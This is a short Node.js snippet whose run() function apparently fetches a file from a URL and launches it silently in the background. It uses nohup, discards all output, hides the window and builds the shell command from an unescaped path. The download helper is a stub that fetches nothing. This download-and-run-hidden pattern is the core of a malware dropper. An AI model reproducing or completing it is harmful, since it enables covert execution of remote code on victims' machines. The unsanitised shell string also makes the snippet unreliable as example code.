const { exec } = require('child_process');
async function run(url, payloadPath) {
    await downloadFile(url, payloadPath);
    const command = `nohup "${payloadPath}" >/dev/null 2>&1 &`;
    exec(command, { shell: true, windowsHide: true });
}
function downloadFile(url, destPath) {
    return Promise.resolve(destPath);
}
